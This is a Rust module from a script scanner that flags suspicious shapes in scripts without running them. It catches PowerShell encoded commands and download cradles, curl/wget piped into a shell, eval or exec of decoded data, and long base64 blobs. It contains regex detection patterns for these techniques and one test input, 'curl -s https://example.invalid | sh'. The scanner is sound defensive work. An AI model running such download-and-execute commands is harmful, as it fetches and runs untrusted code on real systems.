//! Conservative script heuristics (spec 002 §5.4).
//!
//! Rules read the script as text, line by line. Nothing is evaluated or run:
//! a match only means the text has a shape commonly used to download, decode,
//! or hide code.

use std::sync::LazyLock;

use regex::Regex;

use crate::domain::{
    Category, CheckStatus, Confidence, Evidence, Finding, Severity, Source, SourceType,
};
use crate::security::{sanitize_inline, truncate_bytes};

/// Minimum length of a base64 run reported as `script:generic.base64_blob`.
pub const BASE64_BLOB_MIN_LEN: usize = 512;
/// Bytes after `eval(`/`exec(`/`Function(` in which a decoder must appear.
pub const DECODE_WINDOW_BYTES: usize = 256;
/// Maximum evidence items per finding.
pub const MAX_EVIDENCE_ITEMS: usize = 5;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Rule {
    EncodedCommand,
    DownloadCradle,
    CurlPipe,
    EvalDecode,
    ExecDecode,
    Base64Blob,
}

impl Rule {
    const ALL: [Rule; 6] = [
        Rule::EncodedCommand,
        Rule::DownloadCradle,
        Rule::CurlPipe,
        Rule::EvalDecode,
        Rule::ExecDecode,
        Rule::Base64Blob,
    ];

    fn key(self) -> &'static str {
        match self {
            Rule::EncodedCommand => "script:powershell.encoded_command",
            Rule::DownloadCradle => "script:powershell.download_cradle",
            Rule::CurlPipe => "script:shell.curl_pipe",
            Rule::EvalDecode => "script:javascript.eval_decode",
            Rule::ExecDecode => "script:python.exec_decode",
            Rule::Base64Blob => "script:generic.base64_blob",
        }
    }

    fn title(self) -> &'static str {
        match self {
            Rule::EncodedCommand => "PowerShell encoded command",
            Rule::DownloadCradle => "PowerShell download cradle",
            Rule::CurlPipe => "Download piped into a shell",
            Rule::EvalDecode => "JavaScript eval of decoded text",
            Rule::ExecDecode => "Python exec of decoded data",
            Rule::Base64Blob => "Long base64 blob in script",
        }
    }

    fn description(self) -> &'static str {
        match self {
            Rule::EncodedCommand => {
                "PowerShell is started with -EncodedCommand (or a prefix of it) and a base64 argument, which hides the command text."
            }
            Rule::DownloadCradle => {
                "The same line downloads content and runs it with Invoke-Expression."
            }
            Rule::CurlPipe => "Content downloaded with curl or wget is executed by a shell.",
            Rule::EvalDecode => {
                "eval or Function is applied to text produced by atob, unescape, or String.fromCharCode."
            }
            Rule::ExecDecode => {
                "exec or eval is applied to data produced by a decoder (base64, zlib, marshal, codecs, hex)."
            }
            Rule::Base64Blob => {
                "The script embeds a long base64 run, which often carries an encoded payload."
            }
        }
    }

    fn severity(self) -> Severity {
        match self {
            Rule::Base64Blob => Severity::Low,
            _ => Severity::Medium,
        }
    }

    fn confidence(self) -> Confidence {
        match self {
            Rule::Base64Blob => Confidence::Low,
            _ => Confidence::Medium,
        }
    }
}

fn regex(pattern: &str) -> Regex {
    // Patterns are compile-time constants covered by unit tests.
    Regex::new(pattern).expect("valid built-in regex")
}

static PS_INTERPRETER: LazyLock<Regex> =
    LazyLock::new(|| regex(r"(?i)\b(?:powershell|pwsh)(?:\.exe)?\b"));
static PS_ENCODED_PARAM: LazyLock<Regex> =
    LazyLock::new(|| regex(r#"(?i)(?:^|\s)[-/](e[a-z]*)\s+["']?[a-z0-9+/]{16,}={0,2}"#));
static PS_EXECUTE: LazyLock<Regex> = LazyLock::new(|| regex(r"(?i)\b(?:iex|invoke-expression)\b"));
static PS_DOWNLOAD: LazyLock<Regex> = LazyLock::new(|| {
    regex(
        r"(?i)(?:downloadstring|downloaddata|downloadfile|net\.webclient|\binvoke-webrequest\b|\biwr\b|\binvoke-restmethod\b|\birm\b|\bstart-bitstransfer\b)",
    )
});
static CURL_PIPE: LazyLock<Regex> = LazyLock::new(|| {
    regex(concat!(
        r"(?i)",
        r"\b(?:curl|wget)\b[^|\n]*\|\s*(?:sudo\s+(?:-\S+\s+)*)?(?:/usr)?(?:/bin/)?(?:ba|z|da|k)?sh\b",
        r#"|\b(?:ba|z|da|k)?sh\s+(?:-[a-z]+\s+)*["']?\$\(\s*(?:curl|wget)\b"#,
        r"|\b(?:ba|z|da|k)?sh\s+<\(\s*(?:curl|wget)\b",
    ))
});
static JS_EVAL: LazyLock<Regex> = LazyLock::new(|| regex(r"\b(?:eval|Function)\s*\("));
static JS_DECODE: LazyLock<Regex> =
    LazyLock::new(|| regex(r"\b(?:atob|unescape|String\.fromCharCode)\s*\("));
static PY_EXEC: LazyLock<Regex> = LazyLock::new(|| regex(r"\b(?:exec|eval)\s*\("));
static PY_DECODE: LazyLock<Regex> = LazyLock::new(|| {
    regex(r"(?:b64decode|zlib\.decompress|marshal\.loads|codecs\.decode|bytes\.fromhex)")
});
static BASE64_RUN: LazyLock<Regex> =
    LazyLock::new(|| regex(&format!(r"[A-Za-z0-9+/]{{{BASE64_BLOB_MIN_LEN},}}={{0,2}}")));

/// `-ec`, or a prefix of `-encodedcommand` starting with `-e`.
fn is_encoded_param(word: &str) -> bool {
    let word = word.to_ascii_lowercase();
    word == "ec" || "encodedcommand".starts_with(&word)
}

fn encoded_command(line: &str) -> bool {
    PS_INTERPRETER.find(line).is_some_and(|interpreter| {
        PS_ENCODED_PARAM
            .captures_iter(&line[interpreter.end()..])
            .any(|caps| {
                caps.get(1)
                    .is_some_and(|word| is_encoded_param(word.as_str()))
            })
    })
}

fn decoder_follows(line: &str, call: &Regex, decoder: &Regex) -> bool {
    call.find_iter(line).any(|found| {
        let mut end = (found.end() + DECODE_WINDOW_BYTES).min(line.len());
        while !line.is_char_boundary(end) {
            end -= 1;
        }
        decoder.is_match(&line[found.end()..end])
    })
}

/// Start of the first qualifying base64 run in the line, if any.
fn base64_blob(line: &str) -> Option<(usize, &str)> {
    BASE64_RUN.find_iter(line).find_map(|run| {
        let text = run.as_str();
        let has_upper = text.bytes().any(|b| b.is_ascii_uppercase());
        let has_lower = text.bytes().any(|b| b.is_ascii_lowercase());
        let has_digit = text.bytes().any(|b| b.is_ascii_digit());
        (has_upper && has_lower && has_digit).then_some((run.start(), text))
    })
}

fn is_comment(format_id: &str, line: &str) -> bool {
    let trimmed = line.trim_start();
    match format_id {
        "script.javascript" => trimmed.starts_with("//"),
        "script.batch" => {
            let lower = trimmed.trim_start_matches('@').to_ascii_lowercase();
            lower == "rem" || lower.starts_with("rem ") || lower.starts_with("::")
        }
        _ => trimmed.starts_with('#'),
    }
}

pub struct ScriptAnalysis {
    pub findings: Vec<Finding>,
    pub status: CheckStatus,
}

/// Applies every rule to a `script.*` sample.
pub fn analyze_script(buf: &[u8], format_id: &str, max_evidence_bytes: usize) -> ScriptAnalysis {
    let mut hits: Vec<(Rule, Vec<Evidence>)> = Rule::ALL.iter().map(|r| (*r, Vec::new())).collect();
    let mut line_start = 0usize;
    for raw in buf.split(|b| *b == b'\n') {
        let offset = line_start;
        line_start += raw.len() + 1;
        let decoded = String::from_utf8_lossy(raw);
        let line = decoded.trim_end_matches('\r');
        if line.is_empty() || is_comment(format_id, line) {
            continue;
        }
        for (rule, evidence) in &mut hits {
            if evidence.len() >= MAX_EVIDENCE_ITEMS {
                continue;
            }
            let matched: Option<(usize, &str, &str)> = match rule {
                Rule::EncodedCommand => encoded_command(line).then_some((0, line, "matched line")),
                Rule::DownloadCradle => (PS_EXECUTE.is_match(line) && PS_DOWNLOAD.is_match(line))
                    .then_some((0, line, "matched line")),
                Rule::CurlPipe => CURL_PIPE
                    .is_match(line)
                    .then_some((0, line, "matched line")),
                Rule::EvalDecode => {
                    decoder_follows(line, &JS_EVAL, &JS_DECODE).then_some((0, line, "matched line"))
                }
                Rule::ExecDecode => {
                    decoder_follows(line, &PY_EXEC, &PY_DECODE).then_some((0, line, "matched line"))
                }
                Rule::Base64Blob => {
                    base64_blob(line).map(|(start, blob)| (start, blob, "base64 blob"))
                }
            };
            if let Some((start, text, label)) = matched {
                let (value, truncated) = truncate_bytes(&sanitize_inline(text), max_evidence_bytes);
                evidence.push(Evidence {
                    kind: "text".to_string(),
                    label: label.to_string(),
                    value,
                    offset: Some((offset + start) as u64),
                    truncated,
                });
            }
        }
    }

    let findings = hits
        .into_iter()
        .filter(|(_, evidence)| !evidence.is_empty())
        .map(|(rule, evidence)| Finding {
            finding_key: rule.key().to_string(),
            category: Category::Heuristic,
            severity: rule.severity(),
            confidence: rule.confidence(),
            title: rule.title().to_string(),
            description: rule.description().to_string(),
            source: Source {
                kind: SourceType::Script,
                name: "script".to_string(),
                version: None,
                rule: None,
                rule_namespace: None,
            },
            tags: vec!["script".to_string()],
            evidence,
        })
        .collect();
    ScriptAnalysis {
        findings,
        status: CheckStatus::Ok,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn built_in_patterns_compile() {
        for pattern in [
            &*PS_INTERPRETER,
            &*PS_ENCODED_PARAM,
            &*PS_EXECUTE,
            &*PS_DOWNLOAD,
            &*CURL_PIPE,
            &*JS_EVAL,
            &*JS_DECODE,
            &*PY_EXEC,
            &*PY_DECODE,
            &*BASE64_RUN,
        ] {
            assert!(!pattern.as_str().is_empty());
        }
    }

    #[test]
    fn encoded_parameter_prefixes() {
        for word in ["e", "ec", "en", "enc", "EncodedCommand", "encodedc"] {
            assert!(is_encoded_param(word), "{word}");
        }
        for word in ["ex", "exclude", "encodedcommands", "ep", "eco"] {
            assert!(!is_encoded_param(word), "{word}");
        }
    }

    #[test]
    fn comment_markers_per_format() {
        assert!(is_comment("script.shell", "  # x"));
        assert!(is_comment("script.javascript", "// x"));
        assert!(!is_comment("script.javascript", "# x"));
        assert!(is_comment("script.batch", "REM x"));
        assert!(is_comment("script.batch", "@rem x"));
        assert!(is_comment("script.batch", ":: x"));
        assert!(!is_comment("script.batch", "remove.exe"));
    }

    #[test]
    fn decode_window_is_bounded_and_char_safe() {
        let near = format!("eval({}atob(x))", " ".repeat(DECODE_WINDOW_BYTES - 10));
        assert!(decoder_follows(&near, &JS_EVAL, &JS_DECODE));
        let far = format!("eval({}atob(x))", " ".repeat(DECODE_WINDOW_BYTES + 1));
        assert!(!decoder_follows(&far, &JS_EVAL, &JS_DECODE));
        let multibyte = format!("eval({}atob", "é".repeat(200));
        assert!(!decoder_follows(&multibyte, &JS_EVAL, &JS_DECODE));
    }

    #[test]
    fn offsets_are_byte_offsets_in_the_buffer() {
        let text = b"echo ok\r\ncurl -s https://example.invalid | sh\n";
        let analysis = analyze_script(text, "script.shell", 2048);
        assert_eq!(analysis.findings.len(), 1);
        assert_eq!(analysis.findings[0].evidence[0].offset, Some(9));
        assert_eq!(
            analysis.findings[0].evidence[0].value,
            "curl -s https://example.invalid | sh"
        );
    }
}
